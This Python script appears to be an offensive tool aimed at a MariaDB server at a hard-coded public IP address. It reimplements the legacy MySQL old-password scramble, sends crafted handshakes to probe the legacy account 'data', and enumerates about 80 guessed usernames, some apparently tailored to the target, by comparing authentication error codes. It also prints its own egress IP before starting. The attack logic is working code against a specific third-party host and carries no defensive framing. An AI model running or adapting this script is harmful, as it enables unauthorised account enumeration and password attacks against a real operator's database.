#!/usr/bin/env python3
"""Round 3: exhaustive protocol matrix against MariaDB 11.4.13 on the legacy
account `data`, plus a corrected MySQL-4.0 client.

MariaDB 11.4 source (sql_acl.cc / acl101.cc) shows:
  send_plugin_request_packet():  switch_from_long_to_short_scramble
        -> secure_auth(thd) || write(0xfe)            (acl101.cc:11569-11575)
  old_password_authenticate():   after read_packet:
        if pkt_len==0 -> auth_string ? CREDENTIALS : OK
        if secure_auth(thd) -> CR_AUTH_HANDSHAKE      (acl101.cc:12935-12939)
        ... check_scramble_323() is only reached when opt_secure_auth==0
and Sys_secure_auth default = TRUE (sys_vars.cc:3482-3490) => 1275 always.

Variants (all with the CORRECT wire encoding):
  P4  real MySQL 4.0 client: 2B caps + 3B maxpacket + user\\0 + scramble323(pw)\\0
  P4e same with empty password
  Q41 PROTOCOL_41 set, SECURE_CONNECTION and PLUGIN_AUTH clear,
      password field = 8 raw bytes (NUL-terminated like a 4.0 client)
  R41 PROTOCOL_41|SECURE_CONNECTION set (server assumes native),
      password = scramble_323(pw) sent with the 1-byte length prefix
  S41 PROTOCOL_41|SECURE_CONNECTION|PLUGIN_AUTH + plugin mysql_old_password,
      password field = scramble_323(pw) (1-byte length prefix)
"""
import os, socket, struct, hashlib, json

HOST = os.environ.get('BFHOST', '51.210.18.116')
PORT = int(os.environ.get('BFPORT', '3306'))
USER = os.environ.get('BFUSER', 'data')


def h323(pw):
    nr = 1345345333; add = 7; nr2 = 0x12345671
    for ch in pw:
        if ch in (32, 9):
            continue
        tmp = ch
        nr ^= ((((nr & 63) + add) & 0xffffffff) * tmp + (nr << 8)) & 0xffffffff
        nr &= 0xffffffff
        nr2 = (nr2 + ((nr2 << 8) ^ nr)) & 0xffffffff
        add = (add + tmp) & 0xffffffff
    return nr & 0x7fffffff, nr2 & 0x7fffffff


class Rnd:
    def __init__(self, s1, s2):
        self.m = 0x3FFFFFFF; self.s1 = s1 % self.m; self.s2 = s2 % self.m
    def nxt(self):
        s1 = (self.s1 * 3 + self.s2) % self.m
        self.s2 = (s1 + self.s2 + 33) % self.m
        self.s1 = s1
        return s1 / float(self.m)


def scramble323(pw, msg):
    if not pw:
        return b''
    msg = msg[:8]
    a, b = h323(pw.encode()); c, d = h323(msg)
    r = Rnd(a ^ c, b ^ d)
    out = bytearray(int(r.nxt() * 31) + 64 for _ in range(8))
    ex = int(r.nxt() * 31)
    for i in range(8):
        out[i] ^= ex
    return bytes(out)


class MP:
    def __init__(self, s):
        self.s = s; self.seq = 0
    def rd(self):
        h = b''
        while len(h) < 4:
            c = self.s.recv(4 - len(h))
            if not c: return None
            h += c
        ln = h[0] | (h[1] << 8) | (h[2] << 16)
        self.seq = (h[3] + 1) & 0xff
        b = b''
        while len(b) < ln:
            c = self.s.recv(ln - len(b))
            if not c: return None
            b += c
        return b
    def wr(self, body):
        ln = len(body)
        self.s.sendall(bytes([ln & 255, (ln >> 8) & 255, (ln >> 16) & 255, self.seq & 255]) + body)
        self.seq = (self.seq + 1) & 0xff


def greet(s):
    mp = MP(s)
    g = mp.rd()
    if g is None:
        return mp, None
    if g[0] == 0xff:
        return mp, ('GREET_ERR', struct.unpack('<H', g[1:3])[0])
    i = 1; j = g.index(b'\x00', i); i = j + 1
    i += 4
    s1 = g[i:i + 8]; i += 8 + 1
    caps = struct.unpack('<H', g[i:i + 2])[0]; i += 2
    salt2 = b''
    if i < len(g):
        i += 1 + 2
        caps |= struct.unpack('<H', g[i:i + 2])[0] << 16; i += 2
        alen = g[i]; i += 1 + 10
        salt2 = g[i:i + max(13, alen - 8)].replace(b'\x00', b'')
    return mp, dict(caps=caps, s1=s1, s2=salt2)


def run(variant, user, pw, trace):
    s = socket.socket(); s.settimeout(10); s.connect((HOST, PORT))
    mp, info = greet(s)
    if info is None or (isinstance(info, tuple)):
        s.close(); return ('NOGREET', info)
    trace.append('caps=0x%x salt1=%s' % (info['caps'], info['s1'].hex()))
    LP, LF, TR, P41, SEC, PA = 1, 4, 0x2000, 0x200, 0x8000, 0x80000
    if variant.startswith('P4'):
        cc = LP | LF | TR
        body = struct.pack('<H', cc & 0xffff) + bytes([0, 0, 1])  # 0x010000 maxpacket
        body += user.encode() + b'\x00' + (scramble323(pw, info['s1']) if pw else b'') + b'\x00'
    else:
        cc = LP | LF | TR | P41
        if variant.startswith('R41') or variant.startswith('S41'):
            cc |= SEC
        if variant.startswith('S41'):
            cc |= PA
        body = struct.pack('<I', cc) + struct.pack('<I', 16777216) + b'\x21' + b'\x00' * 23
        body += user.encode() + b'\x00'
        if variant.startswith('Q41'):
            body += (scramble323(pw, info['s1']) if pw else b'') + b'\x00'
        else:
            auth = scramble323(pw, info['s1']) if pw else b''
            if cc & SEC:
                body += bytes([len(auth)]) + auth
            else:
                body += auth + b'\x00'
        if cc & PA:
            body += b'mysql_old_password\x00'
    trace.append('SEND caps=0x%x %s' % (cc, body.hex()))
    mp.wr(body)
    for step in range(4):
        p = mp.rd()
        if p is None:
            trace.append('step%d CLOSED' % step); s.close(); return ('CLOSED', step)
        trace.append('step%d tag=0x%02x hex=%s' % (step, p[0] if p else -1, p[:80].hex()))
        if p[0] == 0x00:
            s.close(); return ('OK', p.hex()[:200])
        if p[0] == 0xff:
            code = struct.unpack('<H', p[1:3])[0]; m = p[3:]
            if m[:1] == b'#': m = m[6:]
            s.close(); return ('ERR', (code, m.decode('utf8', 'replace')[:140]))
        if p[0] == 0xfe:
            rest = p[1:]
            if len(rest) == 0:
                trace.append('SHORT-SWITCH')
                mp.wr((scramble323(pw, info['s1']) if pw else b'') + b'\x00'); continue
            k = rest.find(b'\x00'); pn = rest[:k].decode('latin1')
            trace.append('SWITCH %s' % pn)
            mp.wr((scramble323(pw, info['s1']) if pw else b'') + b'\x00'); continue
        if p[0] == 0x01:
            mp.wr(b''); continue
        s.close(); return ('UNKNOWN', p[:30].hex())
    s.close(); return ('LOOP', None)


if __name__ == '__main__':
    print('EGRESS', os.popen('curl -s --max-time 8 https://ifconfig.me/ip').read().strip(), flush=True)
    for v, pw in [('P4', 'x'), ('P4e', ''), ('Q41', 'x'), ('R41', 'x'), ('S41', 'x')]:
        tr = []
        try:
            r = run(v, USER, pw, tr)
        except Exception as e:
            r = ('EXC', type(e).__name__ + ':' + str(e)[:60])
        print('=== %s pw=%r -> %r' % (v, pw, r), flush=True)
        for t in tr:
            print('   ', t, flush=True)
    # legacy-hash enumeration via R41 (1275 = real old-format account)
    USERS = ['data', 'root', 'admin', 'mysql', 'debian-sys-maint', 'psaadm', 'psa',
             'wordpress', 'wp', 'subsonic', 'epernelle', 'nobilis', 'h20', 'seohost',
             'nobilis-france', 'ftp', 'www', 'www-data', 'backup', 'test', 'test1',
             'service', 'admin_user', 'webmaster', 'info', 'contact', 'prestashop',
             'ps_user', 'db', 'database', 'roundcube', 'postfix', 'dovecot', 'mail',
             'supervisor', 'stats', 'logger', 'sys', 'system', 'bitnami', 'app',
             'web', 'sql', 'user', 'guest', 'demo', 'vps', 'server', 'host',
             'zzz_absent_ctl_a', 'zzz_absent_ctl_b', 'data_localhost', 'data_%',
             'admin9l2', 'nfr', 'nobilis_fr', 'directadmin', 'da_admin', 'psacln',
             'psaserv', 'horde', 'roundcubemail', 'sieve', 'managesieve', 'dovecot2',
             'mysqladmin', 'mysqlbackup', 'dbuser', 'web1', 'backup1', 'mailman',
             'postgrey', 'amavis', 'spamd', 'clamav', 'vmail', 'exim', 'nagios', 'apache']
    hits = {}
    for u in USERS:
        tr = []
        try:
            r = run('R41', u, 'x', tr)
        except Exception as e:
            r = ('EXC', type(e).__name__)
        key = str(r[1][0]) if r[0] == 'ERR' else r[0]
        hits[u] = key
        if key != '1045':
            print('DISTINCT %-20s -> %r' % (u, r), flush=True)
    print('ENUM ' + json.dumps(hits), flush=True)
